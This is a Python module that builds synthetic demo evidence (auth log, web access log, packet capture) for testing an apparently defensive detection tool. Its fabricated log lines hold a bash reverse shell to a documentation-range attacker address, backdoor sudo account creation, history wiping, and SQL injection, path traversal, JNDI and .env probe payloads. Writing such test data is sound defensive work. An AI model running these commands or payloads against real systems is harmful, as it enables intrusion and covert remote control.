"""Builds synthetic evidence that triggers the detection rules.

Every address is from a private or documentation range and every file name
starts with ``DEMO``, so demo findings cannot be mistaken for real ones.
"""

from __future__ import annotations

import random
import socket
import struct
from datetime import datetime, timedelta, timezone
from pathlib import Path

_START = datetime(2026, 1, 15, 9, 0, 0, tzinfo=timezone.utc)
ATTACKER = "203.0.113.66"
VICTIM = "10.0.0.20"


def write_demo_evidence(directory: Path) -> tuple[list[Path], Path]:
    """Write demo logs and a capture; return ``(log files, capture file)``."""
    directory.mkdir(parents=True, exist_ok=True)
    auth, web, capture = (directory / n for n in ("DEMO-auth.log", "DEMO-access.log", "DEMO-traffic.pcap"))
    auth.write_bytes(_auth_log().encode())
    web.write_bytes(_access_log().encode())
    capture.write_bytes(_capture())
    return [auth, web], capture


def _auth_log() -> str:
    lines = []

    def log(seconds: int, text: str) -> None:
        when = _START + timedelta(seconds=seconds)
        lines.append(f"{when:%b} {when.day:2d} {when:%H:%M:%S} demo-server {text}")

    log(0, "sshd[900]: Accepted publickey for alice from 10.0.0.5 port 50100 ssh2")
    for i in range(25):
        log(60 + i * 4, f"sshd[{1000 + i}]: Failed password for root from {ATTACKER} port {40000 + i} ssh2")
    log(170, f"sshd[1100]: Accepted password for root from {ATTACKER} port 41000 ssh2")
    for i, user in enumerate(("admin", "oracle", "test", "backup", "deploy", "guest", "ftp", "www")):
        log(300 + i * 20, f"sshd[{1200 + i}]: Failed password for invalid user {user} from 198.51.100.23 port {42000 + i} ssh2")
    log(500, "useradd[1300]: new user: name=support2, UID=1010, GID=1010, home=/home/support2, shell=/bin/bash")
    log(505, "usermod[1301]: add 'support2' to group 'sudo'")
    log(520, f"bash[1302]: root ran: bash -i >& /dev/tcp/{ATTACKER}/4444 0>&1")
    log(540, "bash[1303]: root ran: history -c")
    return "\n".join(lines) + "\n"


def _access_log() -> str:
    lines = []

    def log(seconds: int, ip: str, request: str, status: int, agent: str = "Mozilla/5.0") -> None:
        when = _START + timedelta(seconds=seconds)
        lines.append(f'{ip} - - [{when:%d/%b/%Y:%H:%M:%S} +0000] "{request} HTTP/1.1" {status} 512 "-" "{agent}"')

    for i in range(20):
        log(i * 15, f"192.0.2.{10 + i % 5}", "GET /index.html", 200)
    for i in range(40):
        log(400 + i, ATTACKER, f"GET /backup-{i}.zip", 404, "gobuster/3.6")
    log(460, ATTACKER, "GET /item?id=1%27%20OR%201%3D1--", 200)
    log(465, ATTACKER, "GET /view?file=..%2F..%2F..%2Fetc%2Fpasswd", 403)
    log(470, ATTACKER, "GET /?q=${jndi:ldap://demo.example/a}", 400)
    log(475, ATTACKER, "GET /.env", 404)
    return "\n".join(lines) + "\n"


def _capture() -> bytes:
    rng = random.Random(7)  # fixed seed: the same demo every time
    packets: list[tuple[float, bytes]] = []
    start = _START.timestamp()

    def add(offset: float, src: str, dst: str, protocol: int, body: bytes) -> None:
        ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(body), 0, 0, 64, protocol, 0,
                         socket.inet_aton(src), socket.inet_aton(dst))
        packets.append((start + offset, b"\x02\x00\x00\x00\x00\x01\x02\x00\x00\x00\x00\x02\x08\x00" + ip + body))

    def tcp(offset: float, src: str, sport: int, dst: str, dport: int, flags: int, payload: bytes = b"") -> None:
        add(offset, src, dst, 6, struct.pack("!HHIIBBHHH", sport, dport, 0, 0, 0x50, flags, 1024, 0, 0) + payload)

    def dns(offset: float, src: str, name: str) -> None:
        question = b"".join(bytes([len(x)]) + x.encode() for x in name.split(".")) + b"\x00\x00\x10\x00\x01"
        message = struct.pack("!HHHHHH", 1, 0x0100, 1, 0, 0, 0) + question
        add(offset, src, "10.0.0.1", 17, struct.pack("!HHHH", 53000, 53, 8 + len(message), 0) + message)

    for port in range(1, 61):  # port scan
        tcp(port * 0.05, ATTACKER, 55000, VICTIM, port, 0x02)
    for i in range(12):  # beacon every 60 seconds
        tcp(100 + i * 60 + rng.uniform(-1, 1), VICTIM, 50000 + i, "198.51.100.99", 8443, 0x02)
    letters = "abcdefghijklmnopqrstuvwxyz0123456789"
    for i in range(30):  # DNS tunnelling
        dns(20 + i, VICTIM, "".join(rng.choices(letters, k=40)) + ".tunnel-demo.example")
    dns(5, "10.0.0.5", "www.example.com")
    tcp(60, "10.0.0.5", 51000, VICTIM, 21, 0x18, b"PASS not-a-real-password\r\n")
    tcp(65, ATTACKER, 51001, VICTIM, 80, 0x18,
        b"GET /?id=1+UNION+SELECT+1,2 HTTP/1.1\r\nHost: demo.example\r\nUser-Agent: sqlmap/1.8\r\n\r\n")
    for last in (1, 2):  # two devices claim the gateway address
        mac = bytes([2, 0, 0, 0, 0, last])
        arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2) + mac + socket.inet_aton("10.0.0.1") + bytes(6) + bytes(4)
        packets.append((start + 70 + last, b"\xff" * 6 + mac + b"\x08\x06" + arp))

    packets.sort(key=lambda item: item[0])
    out = [struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1)]
    for when, data in packets:
        out.append(struct.pack("<IIII", int(when), int(when % 1 * 1_000_000), len(data), len(data)) + data)
    return b"".join(out)
